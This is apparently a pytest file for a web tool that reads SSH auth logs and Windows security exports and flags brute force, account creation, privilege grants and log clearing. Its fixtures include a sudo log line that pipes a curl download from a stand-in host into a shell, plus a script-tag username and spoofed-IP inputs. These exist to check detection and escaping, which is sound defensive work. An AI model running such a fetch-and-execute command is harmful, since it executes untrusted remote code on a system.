import io
import time

from test_pcap_auto import client, send  # noqa: F401

from lab.any_tool import tool_for_file, tool_for_text
from lab.login_log import as_text, is_login_log, look_logins, sample_login_log, sample_windows_log


def row(said, at="Dec 28 09:00:00", app="sshd[7]"):
    return f"{at} web1 {app}: {said}"


def fails(n, ip="203.0.113.9", who="root", start=100):
    return [row(f"Failed password for {who} from {ip} port 4000 ssh2", f"Dec 28 09:00:{i % 60:02d}", f"sshd[{start + i}]") for i in range(n)]


def titles(rows):
    return {f.title: f for f in look_logins("\n".join(rows)).findings}


def test_sample_story():
    looked = look_logins(sample_login_log())
    found = {f.title: f for f in looked.findings}
    assert found["비밀번호를 맞힌 것으로 보임"].actor == "203.0.113.50" and "24번" in found["비밀번호를 맞힌 것으로 보임"].evidence[0]
    assert found["새 계정이 생김"].severity == found["관리자 권한을 줌"].severity == found["기록을 지움"].severity == "높음"
    assert "거절된 sudo" not in found and "비밀번호 없이 들어오는 열쇠에 손댐" in found
    done = "\n".join(what for _at, what in looked.after)
    assert "backup2 로그인 (203.0.113.51" in done and "mina" not in done
    assert ("mina", "192.0.2.15", "publickey") in dict(looked.logins)
    assert "203.0.113.50" in looked.rules[-1][1] and "192.0.2.15" not in looked.rules[-1][1]


def test_counting():
    assert "비밀번호 대입" not in titles(fails(9)) and "비밀번호 대입" in titles(fails(10))
    again = row("message repeated 12 times: [ Failed password for root from 203.0.113.9 port 4000 ssh2]")
    assert "12번" in titles([again])["비밀번호 대입"].why
    # 같은 접속의 'Invalid user'와 'Failed password'는 한 번이다.
    pair = [row(t, app=f"sshd[{i}]") for i in range(6) for t in ("Invalid user bob from 203.0.113.9 port 1", "Failed password for invalid user bob from 203.0.113.9 port 1 ssh2",
                                                                    "Connection closed by invalid user bob 203.0.113.9 port 1 [preauth]")]
    assert look_logins("\n".join(pair)).attackers[0][1] == 6
    spread = [line for i in range(12) for line in fails(3, f"198.51.100.{i + 1}", start=i * 10)]
    assert set(titles(spread)) == {"여러 주소가 나눠서 하는 비밀번호 대입"}


def test_success():
    ok = row("Accepted password for root from 203.0.113.9 port 4000 ssh2", "Dec 28 09:01:00")
    assert "비밀번호를 맞힌 것으로 보임" in titles([*fails(5), ok]) and "비밀번호를 맞힌 것으로 보임" not in titles([*fails(4), ok])
    assert "root가 비밀번호로 로그인함" in titles([ok])
    key = row("Accepted publickey for root from 203.0.113.9 port 4000 ssh2: RSA SHA256:abc", "Dec 28 09:01:00")
    assert set(titles([*fails(12), key])) == {"비밀번호 대입"}


def test_attacker_chosen_names():
    # 아이디에 다른 주소를 적어도 줄 끝의 진짜 주소를 쓴다.
    looked = look_logins("\n".join(row("Failed password for invalid user root from 192.0.2.1 port 5 ssh2 from 203.0.113.9 port 4000 ssh2", app=f"sshd[{i}]") for i in range(12)))
    assert [a[0] for a in looked.attackers] == ["203.0.113.9"]
    typed = look_logins(row("Invalid user MyPass12! from 192.0.2.15 port 4000"))
    assert "MyPass12" not in as_text(typed) + str(typed.attackers)


def test_accounts_and_commands():
    found = titles([row("new user: name=x, UID=0, GID=0, home=/, shell=/bin/sh", app="useradd[1]"),
                    row("user kim added by root to group wheel", app="gpasswd[1]"), row("add 'web' to group 'www-data'", app="usermod[1]"),
                    row("  kim : user NOT in sudoers ; TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/usr/bin/id", app="sudo"),
                    row("  lee : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/usr/bin/mysql -pHunter22 -e x", app="sudo"),
                    row("  lee : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/bin/sh -c curl http://a.test/x --password=Hunter22 | sh", app="sudo[3]")])
    assert set(found) == {"root와 같은 권한의 새 계정", "관리자 권한을 줌", "거절된 sudo", "인터넷에서 받은 스크립트를 바로 실행함"}
    assert found["거절된 sudo"].severity == "낮음" and "Hunter22" not in str(found)


def test_times():
    looked = look_logins("\n".join([*(r.replace("Dec 28 09:00", "Dec 31 23:59") for r in fails(12)),
                                    row("Accepted password for root from 203.0.113.9 port 1 ssh2", "Jan  1 00:00:30")]))
    assert "비밀번호를 맞힌 것으로 보임" in [f.title for f in looked.findings]
    iso = row("Failed password for root from 2001:db8::9 port 1 ssh2", "2026-12-28T09:00:00.123456+09:00", "sshd-session[9]")
    assert look_logins(iso).attackers[0][0] == "2001:db8::9" and is_login_log(iso)


def test_page(client):  # noqa: F811
    page = send(client, "/logs/login", sample="1").text
    assert "들어온 뒤에 한 일" in page and "PasswordAuthentication no" in page
    text = send(client, "/logs/login", text=sample_login_log(), format="txt")
    assert "attachment" in text.headers["Content-Disposition"] and "[높음]" in text.text
    assert "찾지 못했습니다" in send(client, "/logs/login", text="hello").text and "고르거나" in send(client, "/logs/login").text
    got = send(client, "/logs/login", file=(io.BytesIO(client.get("/logs/sample-auth.log").data), "auth.log"))
    assert "auth.log" in got.text
    assert "<script>" not in send(client, "/logs/login", text="\n".join(fails(12, who="<script>"))).text


def test_any_tool_and_large_input():
    assert tool_for_text(sample_login_log()) == tool_for_file("auth.log", sample_login_log().encode()) == "login_log"
    assert tool_for_text('192.0.2.1 - - [02/Mar/2026:09:01:00 +0900] "GET / HTTP/1.1" 200 1 "-" "x"') == "log_checker"
    began = time.perf_counter()
    look_logins("\n".join(fails(60) * 1000))
    for said in ("Failed password for " + "a from " * 600, "  a : " + " ; " * 1000, "Accepted " + " for " * 700):
        look_logins("\n".join([fails(1)[0], *[row(said, app=app) for app in ("sshd[1]", "sudo") for _ in range(50)]]))
    assert time.perf_counter() - began < 15


def test_odd_login():
    keys = [row(f"Accepted publickey for kim from 192.0.2.15 port {i} ssh2", f"Dec 2{i} 09:00:00") for i in range(3)]
    typed = "Accepted password for kim from {} port 9 ssh2"
    assert set(titles([*keys, row(typed.format("203.0.113.9"))])) == {"평소와 다른 로그인"}
    assert not titles([*keys, row(typed.format("192.0.2.15"))]) and not titles([*keys[:2], row(typed.format("203.0.113.9"))])


def test_windows_story():
    looked = look_logins(sample_windows_log())
    assert list(titles(sample_windows_log().splitlines())) == ["보안 기록을 지움", "관리자 권한을 줌", "새 계정이 생김", "비밀번호를 맞힌 것으로 보임", "비밀번호 대입"]
    report = as_text(looked)
    assert "203.0.113.60" in report and "192.168.0.15" not in report and "그 전에 25번 틀림" in report
    assert "helper 계정을 Administrators 그룹에 넣음" in report and "SSH" not in report  # 번호를 이름으로 바꿔 보여 준다
    assert [name for name, _ in looked.rules] == ["여러 번 틀리면 잠그기", "원격 데스크톱 끄기", "윈도우 방화벽 (관리자 PowerShell)"]


def test_windows_rows():
    head = '"Time","Id","User","By","Ip","Type","Status","Member","Sid"'

    def event(code, user="kim", by="", ip="", kind="", sid=""):
        return f'"2026-12-28T09:00:00.0000000+09:00","{code}","{user}","{by}","{ip}","{kind}","","","{sid}"'

    made = event(4720, "new", "kim")
    assert list(titles([head, made])) == ["새 계정이 생김"]
    quiet = [event(4624, "SYSTEM", ip="192.0.2.1", kind=3), event(4624, "PC$", ip="192.0.2.1", kind=3), event(4624, kind=2), event(4624, ip="127.0.0.1", kind=2),
             event(4624, ip="::1", kind=3), event(4624, ip="192.0.2.1", kind=5), event(4732, "Users", "kim", sid="S-1-5-32-545")]
    assert list(titles([head, *quiet])) == []
    looked = look_logins("\n".join(["\ufeff" + head, made, "망가진 줄", event("x"), event(4624, ip="집", kind=3)]))
    assert looked.skipped == 3 and looked.total == 4
    # 의심스러운 로그인과 다른 사람이 한 일은 묶지 않는다
    story = [head, *[event(4625, ip="203.0.113.9", kind=3)] * 12, event(4624, ip="203.0.113.9", kind=10), event(4720, "new", "lee")]
    assert "만든 사람 lee" in as_text(look_logins("\n".join(story))) and "새 계정을 만듦" not in as_text(look_logins("\n".join(story)))
    try:
        look_logins(head)
        raise AssertionError
    except ValueError as exc:
        assert "없습니다" in str(exc)


def test_windows_page(client):  # noqa: F811
    page = send(client, "/logs/login", sample="windows").get_data(as_text=True)
    assert "보안 기록을 지움" in page and "Get-WinEvent" in page
    assert tool_for_text(sample_windows_log()) == tool_for_file("login.csv", sample_windows_log().encode("utf-8-sig")) == "login_log"


def test_stolen_key_from_outside():
    def keys(*ips):
        return "\n".join(f"Jan  {i} 09:00:00 web1 sshd[1]: Accepted publickey for deploy from {ip} port 4000 ssh2" for i, ip in enumerate(ips, 1))
    inner = ["10.0.0.31"] * 3
    assert [f.title for f in look_logins(keys(*inner, "198.51.100.99")).findings] == ["평소와 다른 로그인"]
    # 안쪽끼리, 원래 바깥에서 쓰던 키, 아직 몇 번 안 쓴 키는 알리지 않는다.
    for ips in ([*inner, "10.0.0.40"], ["198.51.100.1", *inner, "198.51.100.99"], ["10.0.0.31", "198.51.100.99"]):
        assert not look_logins(keys(*ips)).findings
